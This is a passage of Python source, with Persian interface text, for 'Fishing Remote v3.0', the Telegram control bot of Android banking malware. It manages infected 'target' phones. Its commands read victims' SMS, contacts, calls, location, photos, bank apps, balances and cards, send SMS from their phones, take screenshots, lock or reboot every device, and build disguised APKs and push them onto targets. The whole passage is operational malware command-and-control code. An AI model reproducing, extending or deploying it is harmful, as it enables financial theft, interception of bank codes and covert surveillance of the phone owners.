            return

        apk = apks[idx]
        fn = apk.get("file_name") or "?"

        result = await api.install_apk_on_target(target_id, fn)
        if isinstance(result, dict) and result.get("ok"):
            await _safe_edit(
                q,
                f"✅ <b>دستور نصب ارسال شد</b>\n\n"
                f"📦 <code>{esc(fn)}</code>\n"
                f"🎯 دستگاه: #{target_id}",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔙 APKها", callback_data="a:built_list"),
                     InlineKeyboardButton("🏠 منو", callback_data="m:main")],
                ]),
            )
        else:
            err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
            await _safe_edit(
                q,
                f"❌ خطا در نصب\n<code>{esc(err)}</code>",
                parse_mode="HTML",
                reply_markup=back_kb(f"a:install:{idx}"),
            )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb("a:menu"))
      # ==================== Section: Build (b:*) ====================

async def handle_build_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]

    if action == "cancel":
        context.user_data.pop("build", None)
        context.user_data.pop("build_state", None)
        await _safe_edit(
            q,
            "❌ Build لغو شد",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
            ]),
        )

    elif action == "retry":
        last_build = context.user_data.get("last_build")
        if not last_build:
            await _safe_edit(
                q,
                "⚠️ هیچ Build قبلی نیست",
                reply_markup=back_kb("a:build_start"),
            )
            return

        context.user_data["build"] = {
            "template": last_build.get("template"),
            "template_id": last_build.get("template_id"),
            "app_name": last_build.get("app_name"),
            "package_name": last_build.get("package_name"),
            "file_name": last_build.get("file_name", ""),
            "caption": last_build.get("caption", ""),
            "icon_path": last_build.get("icon_path"),
        }
        context.user_data["build_state"] = "icon"

        await _safe_edit(
            q,
            "🔄 <b>تلاش مجدد</b>\n\n"
            f"📱 نام: {esc(last_build.get('app_name', '?'))}\n"
            f"📝 فایل: {esc(last_build.get('file_name') or 'خودکار')}\n\n"
            "📸 آیکون رو دوباره بفرست",
            parse_mode="HTML",
            reply_markup=icon_step_kb(),
        )

    elif action == "new_name":
        if not context.user_data.get("build"):
            await _safe_edit(q, "⚠️ state از بین رفته", reply_markup=back_kb("a:build_start"))
            return
        context.user_data["build_state"] = "name"
        await _safe_edit(
            q,
            "📱 <b>اسم برنامه رو بفرست</b>\n\n(1 تا 40 کاراکتر)",
            parse_mode="HTML",
            reply_markup=back_kb("a:build_start"),
        )

    elif action == "new_filename":
        if not context.user_data.get("build"):
            await _safe_edit(q, "⚠️ state از بین رفته", reply_markup=back_kb("a:build_start"))
            return
        context.user_data["build_state"] = "filename"
        await _safe_edit(
            q,
            "📝 <b>نام فایل APK رو بفرست</b>\n\n"
            "پسوند <code>.apk</code> خودکار اضافه می‌شه\n"
            "حداکثر ۸۰ کاراکتر",
            parse_mode="HTML",
            reply_markup=filename_step_kb(),
        )

    elif action == "auto_filename":
        build = context.user_data.get("build")
        if not build:
            await _safe_edit(q, "⚠️ state از بین رفته", reply_markup=back_kb("a:build_start"))
            return
        build["file_name"] = ""
        context.user_data["build_state"] = "caption"
        await _safe_edit(
            q,
            "📝 <b>متن APK (Caption)</b>\n\n"
            "می‌تونی Skip کنی تا خودکار ساخته بشه:\n"
            "<code>🎮 {app_name}\n📄 {file_name}\n📏 {size}</code>",
            parse_mode="HTML",
            reply_markup=caption_step_kb(),
        )

    elif action == "auto_caption":
        build = context.user_data.get("build")
        if not build:
            await _safe_edit(q, "⚠️ state از بین رفته", reply_markup=back_kb("a:build_start"))
            return
        build["caption"] = ""
        context.user_data["build_state"] = "icon"
        await _safe_edit(
            q,
            f"📸 <b>حالا آیکون رو بفرست</b>\n\n"
            f"(PNG، مربعی ترجیحاً)",
            parse_mode="HTML",
            reply_markup=icon_step_kb(),
        )

    elif action == "caption_confirm":
        build = context.user_data.get("build") or {}
        context.user_data["build_state"] = "icon"
        await _safe_edit(
            q,
            "📸 <b>حالا آیکون رو بفرست</b>",
            parse_mode="HTML",
            reply_markup=icon_step_kb(),
        )

    elif action == "caption_edit":
        build = context.user_data.get("build") or {}
        build["caption"] = ""
        context.user_data["build_state"] = "caption"
        await _safe_edit(
            q,
            "✏️ <b>متن جدید رو بفرست</b>",
            parse_mode="HTML",
            reply_markup=caption_step_kb(),
        )

    elif action == "redownload":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
            return
        fn = parts[2]
        msg = await q.message.reply_text("📥 دانلود مجدد...")
        blob = await api.download_apk(fn)
        if not blob:
            await msg.edit_text(
                f"❌ دانلود ناموفق\n\n🌐 {api.download_apk_url(fn)}",
                disable_web_page_preview=True,
            )
            return
                caption = f"📦 <b>{esc(fn)}</b>\n📏 {len(blob) // 1024} KB"
        try:
            await q.message.reply_document(
                document=io.BytesIO(blob),
                filename=fn,
                caption=caption,
                parse_mode="HTML",
            )
            await msg.delete()
        except Exception as e:
            await msg.edit_text(f"❌ ارسال ناموفق: {str(e)[:200]}")

    elif action == "resend":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
            return
        fn = parts[2]
        msg = await q.message.reply_text("📤 ارسال مجدد...")
        blob = await api.download_apk(fn)
        if not blob:
            await msg.edit_text(f"❌ خطا — فایل در سرور نیست\n\n🌐 {api.download_apk_url(fn)}")
            return
        caption = f"📦 <b>{esc(fn)}</b>\n📏 {len(blob) // 1024} KB"
        try:
            await q.message.reply_document(
                document=io.BytesIO(blob),
                filename=fn,
                caption=caption,
                parse_mode="HTML",
            )
            await msg.delete()
        except Exception as e:
            await msg.edit_text(f"❌ ارسال ناموفق: {str(e)[:200]}")

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb("m:main"))


# ==================== Section: Alerts (al:*) ====================

async def handle_alerts_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]

    if action == "read_all":
        await api.mark_alerts_read()
        await _safe_edit(
            q,
            "✅ همه‌ی هشدارها به عنوان خوانده‌شده علامت‌گذاری شدن",
            reply_markup=back_home_kb("m:alerts"),
        )

    elif action == "refresh":
        alerts = await api.get_alerts()
        if not isinstance(alerts, list) or not alerts:
            await _safe_edit(q, "🔔 هیچ هشداری نیست", reply_markup=back_home_kb())
            return
        await _safe_edit(
            q,
            f"🔔 <b>هشدارها ({len(alerts)})</b>",
            parse_mode="HTML",
            reply_markup=alerts_kb(alerts),
        )

    elif action == "view":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("m:alerts"))
            return
        aid = parts[2]
        alert = await api.get_alert(aid)
        if not isinstance(alert, dict) or alert.get("error"):
            await _safe_edit(q, "❌ هشدار پیدا نشد", reply_markup=back_kb("m:alerts"))
            return
        text = (
            f"{fmt_alert(alert)}\n"
            f"━━━━━━━━━━━━━━━\n"
            f"🏷️ نوع: <code>{esc(alert.get('type', '?'))}</code>\n"
            f"🎯 دستگاه: #{alert.get('target_id', 0)}\n"
            f"📅 {esc(str(alert.get('created_at', '?')))}"
        )
        await _safe_edit(
            q,
            text,
            parse_mode="HTML",
            reply_markup=back_kb("m:alerts"),
        )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb("m:alerts"))


# ==================== Section: Security (sec:*) ====================

async def handle_security_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]

    if action == "broadcast":
        context.user_data["broadcast_state"] = "text"
        await _safe_edit(
            q,
            "📡 <b>Broadcast</b>\n\n"
            "متن پیام رو بفرست تا به همه‌ی دستگاه‌ها ارسال بشه",
            parse_mode="HTML",
            reply_markup=back_kb("m:sec"),
        )

    elif action == "rebootall":
        targets = await api.get_targets()
        if not isinstance(targets, list) or not targets:
            await _safe_edit(q, "📭 دستگاهی نیست", reply_markup=back_kb("m:sec"))
            return
        count = 0
        for t in targets:
            r = await api.send_command(t["id"], "reboot")
            if isinstance(r, dict) and r.get("ok"):
                count += 1
        await _safe_edit(
            q,
            f"🔄 <b>Reboot</b> برای {count} دستگاه ارسال شد",
            parse_mode="HTML",
            reply_markup=back_kb("m:sec"),
        )

    elif action == "lockall":
        targets = await api.get_targets()
        if not isinstance(targets, list) or not targets:
            await _safe_edit(q, "📭 دستگاهی نیست", reply_markup=back_kb("m:sec"))
            return
        count = 0
        for t in targets:
            r = await api.send_command(t["id"], "lock_device")
            if isinstance(r, dict) and r.get("ok"):
                count += 1
        await _safe_edit(
            q,
            f"🔒 <b>قفل</b> برای {count} دستگاه ارسال شد",
            parse_mode="HTML",
            reply_markup=back_kb("m:sec"),
        )

    elif action == "clearalerts":
        await api.mark_alerts_read()
        await _safe_edit(
            q,
            "🧹 همه‌ی هشدارها خوانده‌شده شدن",
            reply_markup=back_kb("m:sec"),
        )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb("m:sec"))


# ==================== Section: Settings (s:*) ====================

async def handle_settings_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]

    if action == "cache_clear":
        # پاک کردن state کاربر ولی نه همه
        keys_to_keep = {"build", "build_state", "last_build"}
        removed = 0
        for k in list(context.user_data.keys()):
            if k not in keys_to_keep:
                context.user_data.pop(k, None)
                removed += 1
        await _safe_edit(
            q,
            f"🧹 <b>{removed} آیتم</b> از حافظه پاک شد",
            parse_mode="HTML",
            reply_markup=back_kb("m:settings"),
        )

    elif action == "version":
        await _safe_edit(
            q,
            "ℹ️ <b>Fishing Remote Bot</b>\n\n"
            "🔖 نسخه: <code>v3.0</code>\n"
            "🌐 سرور: " + SERVER_URL,
            parse_mode="HTML",
            reply_markup=back_kb("m:settings"),
        )

    elif action == "logs":
        await _safe_edit(
            q,
            "📋 لاگ‌ها در دسترس نیست (endpoint اختیاری)\n\n"
            "💡 در داشبورد وب: /admin/logs",
            reply_markup=back_kb("m:settings"),
        )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb("m:settings"))


# ==================== Section: Confirm (x:*) ====================

async def handle_confirm_section(q, context, parts):
    if len(parts) < 3:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    decision = parts[1]
    action_name = parts[2]
    param = parts[3] if len(parts) > 3 else ""

    if decision == "no":
        # برگشت به callback مشخص شده
        back_cb = ":".join(parts[2:]) if len(parts) > 2 else "m:main"
        back_parts = back_cb.split(":")
        # فراخوانی مستقیم بخش مربوطه
        handlers = {
            "m": handle_menu_section,
            "t": handle_target_section,
            "a": handle_apk_section,
            "al": handle_alerts_section,
        }
        h = handlers.get(back_parts[0])
        if h:
            await h(q, context, back_parts)
        else:
            await _safe_edit(q, "↩️ لغو شد", reply_markup=back_home_kb())
        return

    # decision == "yes"
    if action_name == "del_tpl":
        if not param:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:tpl_list"))
            return
        result = await api.delete_template(param)
        if isinstance(result, dict) and result.get("ok"):
            templates = await api.get_templates()
            if isinstance(templates, list) and templates:
                await _safe_edit(
                    q,
                    f"✅ قالب حذف شد\n\n📋 <b>قالب‌ها ({len(templates)})</b>",
                    parse_mode="HTML",
                    reply_markup=templates_list_kb(templates),
                )
            else:
                await _safe_edit(
                    q,
                    "✅ قالب حذف شد\n\n📋 قالبی نیست",
                    parse_mode="HTML",
                    reply_markup=back_kb("a:menu"),
                )
        else:
            err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
            await _safe_edit(
                q,
                f"❌ خطا: {esc(err)}",
                parse_mode="HTML",
                reply_markup=back_kb("a:tpl_list"),
            )

    elif action_name == "del_apk":
        if not param:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:built_list"))
            return
        result = await api.delete_apk(param)
        # cache رو پاک کن
        context.user_data.pop("apk_cache", None)
        if isinstance(result, dict) and result.get("ok"):
            apks = await api.get_built_apks()
            if isinstance(apks, list) and apks:
                context.user_data["apk_cache"] = apks
                await _safe_edit(
                    q,
                    f"✅ APK حذف شد\n\n📦 <b>APKهای موجود ({len(apks)})</b>",
                    parse_mode="HTML",
                    reply_markup=built_apks_kb(apks),
                )
            else:
                await _safe_edit(
                    q,
                    "✅ APK حذف شد\n\n📦 APKی ساخته نشده",
                    parse_mode="HTML",
                    reply_markup=back_kb("a:menu"),
                )
        else:
            err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
            await _safe_edit(
                q,
                f"❌ خطا: {esc(err)}",
                parse_mode="HTML",
                reply_markup=back_kb("a:built_list"),
            )

    elif action_name == "rebootall":
        await handle_security_section(q, context, ["sec", "rebootall"])

    elif action_name == "lockall":
        await handle_security_section(q, context, ["sec", "lockall"])

    elif action_name == "clearalerts":
        await handle_security_section(q, context, ["sec", "clearalerts"])

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_home_kb())
      # ==================== Command Handlers ====================

async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ دسترسی ندارید")
        return
    context.user_data.clear()
    targets = await api.get_targets()
    unread = await api.get_unread_alerts()
    tc = len(targets) if isinstance(targets, list) else 0
    ac = len(unread) if isinstance(unread, list) else 0
    await update.message.reply_text(
        "🎯 <b>Fishing Remote v3.0</b>\n\nیکی از گزینه‌ها رو انتخاب کن:",
        parse_mode="HTML",
        reply_markup=main_menu_kb(tc, ac),
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "❓ <b>راهنما</b>\n\n"
        "/start — منوی اصلی\n"
        "/targets — لیست دستگاه‌ها\n"
        "/stats — آمار\n"
        "/balance — موجودی\n"
        "/cards — کارت‌ها\n"
        "/build — ساخت APK\n"
        "/cancel — لغو\n"
        "/help — همین پیام\n\n"
        "💡 از دکمه‌های منو استفاده کن!",
        parse_mode="HTML",
    )


async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.pop("build", None)
    context.user_data.pop("build_state", None)
    context.user_data.pop("sms_state", None)
    context.user_data.pop("sms_target", None)
    context.user_data.pop("broadcast_state", None)
    await update.message.reply_text("❌ لغو شد", reply_markup=main_menu_kb())


async def cmd_targets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    targets = await api.get_targets()
    if not isinstance(targets, list) or not targets:
        await update.message.reply_text("📭 دستگاهی متصل نیست")
        return
    await update.message.reply_text(
        f"🎯 <b>دستگاه‌ها ({len(targets)})</b>",
        parse_mode="HTML",
        reply_markup=targets_list_kb(targets),
    )


async def cmd_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /info [target_id]")
        return
    target = await api.get_target(context.args[0])
    if not isinstance(target, dict) or target.get("error"):
        await update.message.reply_text(f"❌ دستگاه {context.args[0]} پیدا نشد")
        return
    await update.message.reply_text(
        fmt_device_info(target),
        parse_mode="HTML",
        reply_markup=back_kb(f"t:view:{target['id']}"),
    )


async def cmd_balance(update: Update, context: ContextTypes.DEFAULT_TYPE):
    targets = await api.get_targets()
    if not isinstance(targets, list) or not targets:
        await update.message.reply_text("📭 دستگاهی نیست")
        return
    total = sum(t.get("total_balance", 0) or 0 for t in targets)
    lines = ["💰 <b>موجودی دستگاه‌ها</b>", "━━━━━━━━━━━━━━━"]
    for t in targets[:20]:
        lines.append(fmt_balance_line(t))
    lines.append("━━━━━━━━━━━━━━━")
    lines.append(f"<b>جمع کل:</b> {fmt_num(total)} ریال")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_cards(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cards = await api.get_all_cards()
    if not isinstance(cards, list) or not cards:
        await update.message.reply_text("📭 کارتی نیست")
        return
    await update.message.reply_text(
        f"💳 <b>کارت‌ها ({len(cards)})</b>",
        parse_mode="HTML",
        reply_markup=cards_list_kb(cards),
    )


async def cmd_gallery(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /gallery [target_id]")
        return
    tid = context.args[0]
    photos = await api.get_gallery(tid)
    if isinstance(photos, dict) and "data" in photos:
        photos = photos["data"]
    if not isinstance(photos, list) or not photos:
        await update.message.reply_text("🖼️ گالری خالیه")
        return
    await update.message.reply_text(
        f"🖼️ <b>گالری ({len(photos)})</b>",
        parse_mode="HTML",
        reply_markup=gallery_kb(photos, tid),
    )


async def cmd_gallery_web(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /gallery_web [target_id]")
        return
    url = api.gallery_url(context.args[0])
    await update.message.reply_text(
        f"🌐 <b>گالری وب</b>\n\n{url}",
        parse_mode="HTML",
        disable_web_page_preview=False,
    )


async def cmd_fetch_gallery(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /fetch_gallery [target_id]")
        return
    await api.send_command(context.args[0], "fetch_gallery")
    await update.message.reply_text(f"📤 دستور به #{context.args[0]} ارسال شد")


async def cmd_sms(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /sms [target_id]")
        return
    tid = context.args[0]
    data = await api.get_messages(tid, limit=15)
    msgs = data.get("data") if isinstance(data, dict) else data
    if not isinstance(msgs, list) or not msgs:
        await update.message.reply_text("📭 پیامی نیست")
        return
    lines = [f"📩 پیام‌ها ({len(msgs)})", "━━━━━━━━━━━━━━━"]
    for m in msgs[:15]:
        lines.append(fmt_msg(m))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_send(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 3:
        await update.message.reply_text("استفاده: /send [target_id] [phone] [message]")
        return
    tid = context.args[0]
    phone = context.args[1]
    msg = " ".join(context.args[2:])
    result = await api.send_sms(tid, phone, msg)
    if isinstance(result, dict) and result.get("ok"):
        await update.message.reply_text(
            f"✅ SMS ارسال شد\n📞 {phone}\n💬 {msg[:100]}"
        )
    else:
        err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
        await update.message.reply_text(f"❌ خطا: {err}")


async def cmd_apps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /apps [target_id]")
        return
    apps = await api.get_apps(context.args[0])
    if not isinstance(apps, list) or not apps:
        await update.message.reply_text("📭 اپی نیست")
        return
    lines = [f"📦 اپ‌ها ({len(apps)})", "━━━━━━━━━━━━━━━"]
    for a in apps[:20]:
        lines.append(fmt_app(a))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_bank_apps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /bank_apps [target_id]")
        return
    apps = await api.get_bank_apps(context.args[0])
    if not isinstance(apps, list) or not apps:
        await update.message.reply_text("🏦 اپ بانکی نیست")
        return
    lines = [f"🏦 اپ‌های بانکی ({len(apps)})", "━━━━━━━━━━━━━━━"]
    for a in apps[:20]:
        lines.append(fmt_app(a))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_fetch_bank_apps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /fetch_bank_apps [target_id]")
        return
    await api.send_command(context.args[0], "list_bank_apps")
    await update.message.reply_text(f"📤 دستور به #{context.args[0]} ارسال شد")


async def cmd_contacts(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /contacts [target_id]")
        return
    contacts = await api.get_contacts(context.args[0])
    if not isinstance(contacts, list) or not contacts:
        await update.message.reply_text("👥 مخاطبی نیست")
        return
    lines = [f"👥 مخاطب‌ها ({len(contacts)})", "━━━━━━━━━━━━━━━"]
    for c in contacts[:20]:
        lines.append(fmt_contact(c))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_screenshot(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /screenshot [target_id]")
        return
    await api.send_command(context.args[0], "take_screenshot")
    await update.message.reply_text(f"📸 دستور به #{context.args[0]} ارسال شد")


async def cmd_location(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /location [target_id]")
        return
    loc = await api.get_location(context.args[0])
    if not isinstance(loc, dict):
        await update.message.reply_text("❌ خطا در دریافت موقعیت")
        return
    await update.message.reply_text(
        fmt_location(loc),
        parse_mode="HTML",
        disable_web_page_preview=False,
    )


async def cmd_notifications(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /notifications [target_id]")
        return
    notifs = await api.get_notifications(context.args[0])
    if not isinstance(notifs, list) or not notifs:
        await update.message.reply_text("🔔 اعلانی نیست")
        return
    lines = [f"🔔 اعلان‌ها ({len(notifs)})", "━━━━━━━━━━━━━━━"]
    for n in notifs[:15]:
        lines.append(fmt_notification(n))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_calls(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /calls [target_id]")
        return
    calls = await api.get_calls(context.args[0])
    if not isinstance(calls, list) or not calls:
        await update.message.reply_text("📞 تماسی نیست")
        return
    lines = [f"📞 تماس‌ها ({len(calls)})", "━━━━━━━━━━━━━━━"]
    for c in calls[:15]:
        icon = "📥" if c.get("type") == "incoming" else "📤"
        lines.append(
            f"{icon} <code>{esc(c.get('phone_number', '?'))}</code> — "
            f"{c.get('duration', 0)}s"
        )
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_gateways(update: Update, context: ContextTypes.DEFAULT_TYPE):
    gws = await api.get_gateways()
    if not isinstance(gws, list) or not gws:
        await update.message.reply_text("💳 Gatewayی ثبت نشده")
        return
    lines = ["💳 <b>Gatewayها</b>", "━━━━━━━━━━━━━━━"]
    for g in gws[:15]:
        e = "🟢" if g.get("is_active") else "🔴"
        lines.append(f"{e} {esc(g.get('name', '?'))} — {esc(g.get('bank_name', '?'))}")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_transactions(update: Update, context: ContextTypes.DEFAULT_TYPE):
    txs = await api.get_transactions()
    if not isinstance(txs, list) or not txs:
        await update.message.reply_text("💸 تراکنشی نیست")
        return
    lines = ["💸 <b>تراکنش‌ها</b>", "━━━━━━━━━━━━━━━"]
    for tx in txs[:15]:
        lines.append(fmt_transaction(tx))
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    stats = await api.get_stats()
    if not isinstance(stats, dict):
        await update.message.reply_text("⚠️ خطا در دریافت آمار")
        return
    await update.message.reply_text(
        fmt_stats(stats),
        parse_mode="HTML",
        reply_markup=nav_kb("m:stats"),
    )


async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /broadcast [message]")
        return
    msg = " ".join(context.args)
    targets = await api.get_targets()
    if not isinstance(targets, list) or not targets:
        await update.message.reply_text("📭 دستگاهی نیست")
        return
    count = 0
    for t in targets:
        r = await api.send_command(t["id"], "broadcast", {"message": msg})
        if isinstance(r, dict) and r.get("ok"):
            count += 1
    await update.message.reply_text(f"📡 Broadcast به {count} دستگاه ارسال شد")


async def cmd_scan_cards(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("استفاده: /scan_cards [target_id]")
        return
    await api.send_command(context.args[0], "scan_cards")
    await update.message.reply_text(f"🔍 اسکن کارت به #{context.args[0]} ارسال شد")


async def cmd_templates(update: Update, context: ContextTypes.DEFAULT_TYPE):
    templates = await api.get_templates()
    if not isinstance(templates, list) or not templates:
        await update.message.reply_text(
            "📋 قالبی نیست\n\n💡 یه فایل APK بفرست تا قالب بشه"
        )
        return
    await update.message.reply_text(
        f"📋 <b>قالب‌ها ({len(templates)})</b>",
        parse_mode="HTML",
        reply_markup=templates_list_kb(templates),
    )


async def cmd_build(update: Update, context: ContextTypes.DEFAULT_TYPE):
    templates = await api.get_templates()
    if not isinstance(templates, list) or not templates:
        await update.message.reply_text(
            "📋 قالبی نیست\n\n💡 یه فایل APK بفرست تا قالب بشه"
        )
        return
    context.user_data.pop("build", None)
    context.user_data.pop("build_state", None)
    await update.message.reply_text(
        "🔨 <b>Build APK</b>\n\nقالب رو انتخاب کن:",
        parse_mode="HTML",
        reply_markup=templates_build_kb(templates),
    )


async def cmd_apk_list(update: Update, context: ContextTypes.DEFAULT_TYPE):
    apks = await api.get_built_apks()
    if not isinstance(apks, list) or not apks:
        await update.message.reply_text("📦 APKی ساخته نشده")
        return
    context.user_data["apk_cache"] = apks
    await update.message.reply_text(
        f"📦 <b>APKها ({len(apks)})</b>",
        parse_mode="HTML",
        reply_markup=built_apks_kb(apks),
    )


async def cmd_install_apk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        await update.message.reply_text("استفاده: /install_apk [target_id] [filename]")
        return
    result = await api.install_apk_on_target(context.args[0], context.args[1])
    if isinstance(result, dict) and result.get("ok"):
        await update.message.reply_text(
            f"✅ ارسال شد\n📦 {context.args[1]}\n🎯 #{context.args[0]}"
        )
    else:
        err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
        await update.message.reply_text(f"❌ خطا: {err}")


async def cmd_build_and_install(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        await update.message.reply_text("استفاده: /build_install [target_id] [template]")
        return
    target_id = context.args[0]
    template_name = context.args[1]
    status = await update.message.reply_text(f"🔨 Build + Install...")
    result = await api.build_and_install({
        "template": template_name,
        "target_id": int(target_id),
        "config": {
            "package_name": f"com.fishing.app{target_id}",
            "app_name": "Game",
            "version_code": int(time.time()) % 100000,
            "version_name": "1.0.0",
        },
    })
    if isinstance(result, dict) and result.get("ok"):
        data = result.get("data", {})
        await status.edit_text(
            f"✅ تمام!\n📦 {data.get('filename', '?')}\n🎯 #{target_id}"
        )
    else:
        err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
        await status.edit_text(f"❌ خطا: {err}")


async def cmd_upload_apk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "📤 <b>آپلود قالب APK</b>\n\n"
        "فایل APK رو الان بفرست",
        parse_mode="HTML",
        reply_markup=back_kb("m:apk"),
    )
  # ==================== Build Flow: Text Handlers ====================

async def handle_build_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """پردازش متن ورودی در مراحل build"""
    state = context.user_data.get("build_state")
    if state not in ("name", "filename", "caption"):
        return

    text = (update.message.text or "").strip()
    if not text:
        return

    if state == "name":
        await _handle_name_step(update, context, text)
    elif state == "filename":
        await _handle_filename_step(update, context, text)
    elif state == "caption":
        await _handle_caption_step(update, context, text)


async def _handle_name_step(update, context, text):
    if not 1 <= len(text) <= 40:
        await update.message.reply_text("⚠️ اسم باید 1 تا 40 کاراکتر باشه، دوباره بفرست")
        return

    build = context.user_data.get("build") or {}
    build["app_name"] = text
    build["package_name"] = make_package(text)
    context.user_data["build"] = build
    context.user_data["build_state"] = "filename"

    await update.message.reply_text(
        f"✅ نام: <b>{esc(text)}</b>\n"
        f"🏷️ پکیج: <code>{build['package_name']}</code>\n\n"
        f"<b>مرحله ۲ از ۴</b> — نام فایل APK؟\n\n"
        f"💡 یه اسم مثل <code>game_v2</code> بفرست\n"
        f"یا Skip کن تا خودکار ساخته بشه",
        parse_mode="HTML",
        reply_markup=filename_step_kb(),
    )


async def _handle_filename_step(update, context, text):
    if len(text) > 80:
        await update.message.reply_text("⚠️ حداکثر ۸۰ کاراکتر!")
        return

    build = context.user_data.get("build") or {}
    build["file_name"] = text
    context.user_data["build"] = build
    context.user_data["build_state"] = "caption"

    preview = fmt_filename_preview(text)
    await update.message.reply_text(
        f"✅ نام فایل: {preview}\n\n"
        f"<b>مرحله ۳ از ۴</b> — متن (Caption) APK؟\n\n"
        f"💡 یه متن دلخواه بفرست (با HTML و emoji)\n"
        f"یا Skip کن تا خودکار ساخته بشه",
        parse_mode="HTML",
        reply_markup=caption_step_kb(),
    )


async def _handle_caption_step(update, context, text):
    if len(text) > 1024:
        await update.message.reply_text(
            f"⚠️ حداکثر ۱۰۲۴ کاراکتر!\n(الان: {len(text)})"
        )
        return

    build = context.user_data.get("build") or {}
    build["caption"] = text
    context.user_data["build"] = build

    # پیش‌نمایش
    preview = fmt_caption_preview(text)
    await update.message.reply_text(
        f"👁 <b>پیش‌نمایش Caption</b>\n\n{preview}\n\n"
        f"تایید می‌کنی؟",
        parse_mode="HTML",
        reply_markup=caption_preview_kb(),
    )


# ==================== Build Flow: Photo Handler ====================

async def handle_build_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """پردازش عکس آیکون در مرحله build"""
    state = context.user_data.get("build_state")
    if state != "icon":
        return

    build = context.user_data.get("build")
    if not build:
        return

    # در حال پردازش
    if context.user_data.get("build_in_progress"):
        await update.message.reply_text("⏳ یه Build دیگه در حال انجامه...")
        return
    context.user_data["build_in_progress"] = True

    try:
        await _process_build_photo(update, context, build)
    except Exception as e:
        log.exception("build photo error")
        await update.message.reply_text(
